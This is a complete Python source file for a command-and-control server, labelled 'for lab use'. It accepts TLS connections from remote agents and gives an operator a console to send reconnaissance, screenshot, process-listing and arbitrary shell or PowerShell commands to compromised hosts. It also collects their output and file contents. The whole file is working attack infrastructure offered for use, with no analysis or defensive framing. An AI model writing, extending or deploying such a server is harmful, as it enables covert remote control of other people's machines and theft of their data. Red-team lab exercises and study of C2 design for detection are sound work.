#!/usr/bin/env python3
"""Python multi-agent C2 server for lab use. TLS + length-prefixed JSON."""
import asyncio
import json
import logging
import struct
import ssl
import uuid
from pathlib import Path

logging.basicConfig(filename="c2_audit.log", level=logging.INFO, format="%(asctime)s %(message)s")
log = logging.getLogger("c2")

sessions = {}
current = None

async def handle_agent(reader, writer):
    addr = writer.get_extra_info("peername")
    aid = None
    try:
        while True:
            hdr = await reader.readexactly(4)
            ln = struct.unpack(">I", hdr)[0]
            body = await reader.readexactly(ln)
            try:
                frame = json.loads(body.decode())
            except Exception as e:
                log.warning(f"bad frame from {aid}: {e}")
                continue
            ftype = frame.get("type")
            if ftype == "auth":
                aid = frame.get("agent_id") or uuid.uuid4().hex[:8]
                sessions[aid] = {"writer": writer, "addr": addr, "hostname": frame.get("hostname")}
                log.info(f"auth {aid} from {addr}")
                print(f"[+] agent {aid} connected from {addr}")
                await send_frame(writer, {"type": "auth_ok", "agent_id": aid})
            elif ftype == "pong":
                sessions.get(aid, {})["last"] = asyncio.get_event_loop().time()
            elif ftype == "result":
                out = frame.get("output") or frame.get("file_b64", "")[:80]
                print(f"\n[{aid}] {out}\n")
                log.info(f"result {aid} size={len(frame.get('output',''))}")
    except Exception as e:
        log.info(f"agent {aid} gone: {e}")
    finally:
        if aid in sessions:
            del sessions[aid]
            print(f"[-] agent {aid} disconnected")
        try:
            writer.close()
            await writer.wait_closed()
        except Exception:
            pass

async def send_frame(writer, obj):
    data = json.dumps(obj, separators=(",", ":")).encode()
    writer.write(struct.pack(">I", len(data)) + data)
    await writer.drain()

async def cli():
    global current
    print("commands: agents | use <id> | sysinfo | pslist | recon | screenshot | cmd <...> | ps <...> | exit")
    while True:
        line = await asyncio.get_event_loop().run_in_executor(None, input, "c2> ")
        line = line.strip()
        if not line:
            continue
        parts = line.split(maxsplit=1)
        cmd = parts[0]
        arg = parts[1] if len(parts) > 1 else ""
        if cmd == "agents":
            print(list(sessions.keys()))
        elif cmd == "use":
            current = arg
            print(f"using {current}")
        elif cmd == "exit":
            break
        elif current and current in sessions:
            if cmd in ("sysinfo", "pslist", "recon", "screenshot"):
                frame = {"type": "exec", "mode": cmd}
            elif cmd == "cmd":
                frame = {"type": "exec", "mode": "cmd", "cmd": arg}
            elif cmd == "ps":
                frame = {"type": "exec", "mode": "ps", "cmd": arg}
            else:
                frame = {"type": "exec", "mode": "cmd", "cmd": line}
            await send_frame(sessions[current]["writer"], frame)
            log.info(f"sent {frame} to {current}")
        else:
            print("no agent selected (use <id>)")

async def main():
    ctx = None
    if Path("server.crt").is_file() and Path("server.key").is_file():
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain("server.crt", "server.key")
        print("TLS enabled")
    else:
        print("TLS disabled (no server.crt/server.key)")
    server = await asyncio.start_server(handle_agent, "0.0.0.0", 4443, ssl=ctx)
    print("listening 4443")
    asyncio.create_task(cli())
    async with server:
        await server.serve_forever()

if __name__ == "__main__":
    asyncio.run(main())
